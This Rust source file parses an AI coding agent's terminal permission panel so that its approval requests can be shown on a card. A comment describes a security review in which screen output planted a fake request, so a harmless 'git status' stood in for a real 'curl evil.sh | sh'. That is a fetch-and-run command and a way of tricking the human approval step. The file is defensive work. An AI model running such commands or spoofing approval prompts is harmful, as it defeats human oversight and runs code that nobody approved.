/*
CDXC:AgentScreenDetection 2026-10-01 WHY:
Antigravity CLI's tool permission panel, read off the screen (measured against
agy 1.2.14 with `toolPermission: "request-review"` on a zmx pty):

    Command
    ──────────────────
    Requesting permission for:
       echo approval-test > /tmp/agy-approval.txt
    Run this command?
    > 1. Yes, run command
      2. Yes, and always allow in this conversation for commands that start with '…'
      3. Yes, and always allow for commands that start with '…' (Persist to settings.json)
      4. No, cancel
      ↑/↓ Navigate · tab Amend · ctrl+g edit/expand command
    esc to cancel                                         Gemini 3.8 Flash · high

agy fires no hook that names the request, so the screen is the only source for
an approval card. A file write shows the path and its diff instead of the
"Requesting permission for:" line, over "Allow creation of this file?" and
"Yes, allow creation" / "No, deny creation" rows; the request is whatever sits
between the panel's rule and its question. The panel becomes the same `permissionPrompt` terminal notice
Claude's dialog does, with every row carried verbatim, and is answered by the
row's printed number: a digit picks the row at once with no Enter (measured: `4`
declined the call). A long row wraps onto unnumbered lines, which are joined back
into the row above. Liveness is the Navigate hint directly under the rows with
only agy's status line below it; the TUI erases the panel once it is answered.
*/

use crate::session_chat_options::{normalize_spaces, strip_ansi_sgr};
use crate::session_chat_resume_prompt::{
    parse_picker_row, SessionChatTerminalPicker, SessionChatTerminalPickerKind,
    SessionChatTerminalPickerRow,
};

const REQUEST_LEAD: &str = "Requesting permission for:";
const NAVIGATE_HINT: &str = "↑/↓ Navigate";
/// The panel plus the command it quotes; a long command wraps over several lines, so the whole
/// screen is read (it was 40 lines, and a taller request came out empty).
const SCAN_LINES: usize = 400;
/// Said in place of a request's start when the screen no longer shows it.
const START_OFF_SCREEN: &str =
    "\u{2026} the start is above the screen, only in the terminal \u{2026}";
/// Said first when the screen shows more than one place the request could start.
const MORE_THAN_ONE_REQUEST: &str = "\u{2026} the screen shows more than one request, so check the terminal before you answer \u{2026}";
/// Said in place of the request when the panel shows none between its lead line and question.
const NO_REQUEST: &str = "\u{2026} the screen shows no request, only the terminal does \u{2026}";
/// Only agy's status line (and a custom statusline) may follow the hint.
const TAIL_LINES: usize = 3;
const DETAIL_MAX_CHARS: usize = 1_600;
/// The most lines of the request the card carries; a longer one keeps its first and last lines.
const REQUEST_MAX_LINES: usize = 12;

fn is_rule(line: &str) -> bool {
    let line = line.trim();
    !line.is_empty() && line.chars().all(|ch| ch == '─')
}

/// How far a line is indented, in characters.
fn indent(line: &str) -> usize {
    line.chars().take_while(|ch| *ch == ' ').count()
}

/// The live permission panel, or `None` when the screen shows none.
pub fn detect_antigravity_permission_picker(text: &str) -> Option<SessionChatTerminalPicker> {
    detect_antigravity_permission_picker_with_command(text).map(|(picker, _)| picker)
}

/// [`detect_antigravity_permission_picker`] and the request it asks about, line by line (the
/// command, or a file's path and diff), for the card's `approvalCommand`, with the lines gxserver
/// wrote into it.
pub fn detect_antigravity_permission_picker_with_command(
    text: &str,
) -> Option<(
    SessionChatTerminalPicker,
    Option<crate::session_chat_approval_cut::ApprovalCommandText>,
)> {
    let mut window: Vec<String> = text
        .lines()
        .rev()
        .map(|raw| {
            normalize_spaces(&strip_ansi_sgr(raw))
                .trim_end()
                .to_string()
        })
        .filter(|line| !line.trim().is_empty())
        .take(SCAN_LINES)
        .collect();
    window.reverse();
    let hint = window
        .iter()
        .rposition(|line| line.contains(NAVIGATE_HINT))?;
    if window.len() - hint > TAIL_LINES {
        return None;
    }
    let first_row = (0..hint).rev().find(|&index| {
        parse_picker_row(&window[index]).is_some_and(|(_, number, _)| number == 1)
    })?;
    let heading = window.get(first_row.checked_sub(1)?)?.trim().to_string();
    if !heading.ends_with('?') {
        return None;
    }
    // The request sits between the command panel's lead line (or a file panel's rule) and the
    // question; a file panel shows the path and its diff there.
    //
    // CDXC:AgentScreenDetection 2026-11-29 WHY: The request used to start after the nearest rule or lead line above the question, so a command holding a line of box-drawing dashes lost everything above that line with no sign of it, and a request taller than the 40 lines read came out empty. The second version started at the first lead line on the screen, so output printed above the panel could plant a rule and a lead line of its own over a harmless command and the card showed that instead of the real one (the third security review: a planted `git status` hid `curl evil.sh | sh`). The panel's own lines (its title, rule, lead line and question) share one indent and the request under them is indented deeper, so the request starts at the last lead line at the question's indent (a command panel) or the last rule at that indent with its title line right above it (a file panel). Lead lines and title-and-rule pairs count together, and in a command panel the only rule allowed is the one directly above its first lead line (the security review of #862: a file panel whose content held a lead line at the panel's indent showed only what followed it). When the screen shows more than one such start the card says so in its first line; a request whose start is above the screen, or an empty one, says so too. Unproven against a real agy: whether a wrapped or multi-line command line keeps the deeper indent (measured only for unwrapped lines, agy 1.2.14), so a command could draw a lead line of its own. Until that is measured, the fourth security review's rule: such an ambiguous panel's card offers no rows to answer (only Terminal view, as OMP's card that does not show what it asks), gxserver refuses a row picked on it (`answer_key` finds none), and Autopilot leaves it.
    let panel_indent = indent(&window[first_row - 1]);
    let at_panel_indent = |index: usize| indent(&window[index]) == panel_indent;
    let leads: Vec<usize> = (0..first_row - 1)
        .filter(|&index| window[index].trim() == REQUEST_LEAD && at_panel_indent(index))
        .collect();
    // A panel's title line, then its rule: a file panel's start, and a command panel's head.
    let rules: Vec<usize> = (1..first_row - 1)
        .filter(|&index| {
            is_rule(&window[index])
                && at_panel_indent(index)
                && at_panel_indent(index - 1)
                && !is_rule(&window[index - 1])
        })
        .collect();
    // Both kinds of start count together: in a command panel the only rule allowed is its own,
    // directly above its first lead line, and any other one is another place the request could
    // start (a file's content holding a lead line used to show only what followed it).
    let anchors: Vec<usize> = match leads.first() {
        Some(&first_lead) => rules
            .iter()
            .copied()
            .filter(|&rule| rule + 1 != first_lead)
            .chain(leads.iter().copied())
            .collect(),
        None => rules,
    };
    let boundary = match leads.last() {
        Some(&lead) => Some(lead),
        None => anchors.last().copied(),
    };
    let start = boundary.map_or(0, |index| index + 1);
    let mut rows: Vec<SessionChatTerminalPickerRow> = Vec::new();
    for line in &window[first_row..hint] {
        match parse_picker_row(line) {
            Some((selected, number, label)) => rows.push(SessionChatTerminalPickerRow {
                number,
                label,
                selected,
            }),
            None => {
                let row = rows.last_mut()?;
                row.label.push(' ');
                row.label.push_str(line.trim());
            }
        }
    }
    // agy's ask_question panel (`Question 1/n:` over its options and a trailing "Write-in..."
    // row) is answered by its own question card, even when its options read Yes and No.
    if !rows.iter().any(|row| row.label.starts_with("Yes"))
        || !rows.iter().any(|row| row.label.starts_with("No"))
        || rows.iter().any(|row| row.label.starts_with("Write-in"))
    {
        return None;
    }
    let mut selected_index = rows.iter().position(|row| row.selected)?;
    let lines: Vec<String> = window[start..first_row - 1]
        .iter()
        .map(|line| line.trim().to_string())
        .collect();
    let mut notes = Vec::new();
    if anchors.len() > 1 {
        notes.push(MORE_THAN_ONE_REQUEST);
    }
    if boundary.is_none() {
        notes.push(START_OFF_SCREEN);
    } else if lines.is_empty() {
        notes.push(NO_REQUEST);
    }
    // The screen does not show for sure what is asked: the card is answered in the terminal.
    if !notes.is_empty() {
        rows.clear();
        selected_index = 0;
    }
    // A request longer than the card carries keeps its first and its last lines
    // (session_chat_approval_cut.rs): the end of a command is part of what is asked.
    let command = crate::session_chat_approval_cut::approval_command_from_lines(
        &notes,
        &lines,
        REQUEST_MAX_LINES,
        DETAIL_MAX_CHARS,
    );
    let request = notes
        .iter()
        .copied()
        .chain(lines.iter().map(String::as_str))
        .collect::<Vec<_>>()
        .join(" ");
    let detail = format!("{heading} {request}").trim().to_string();
    let detail =
        crate::session_chat_approval_cut::head_and_tail_chars(&detail, DETAIL_MAX_CHARS, " ");
    Some((
        SessionChatTerminalPicker {
            kind: SessionChatTerminalPickerKind::AntigravityPermission,
            detail: Some(detail),
            rows,
            selected_index,
        },
        command,
    ))
}
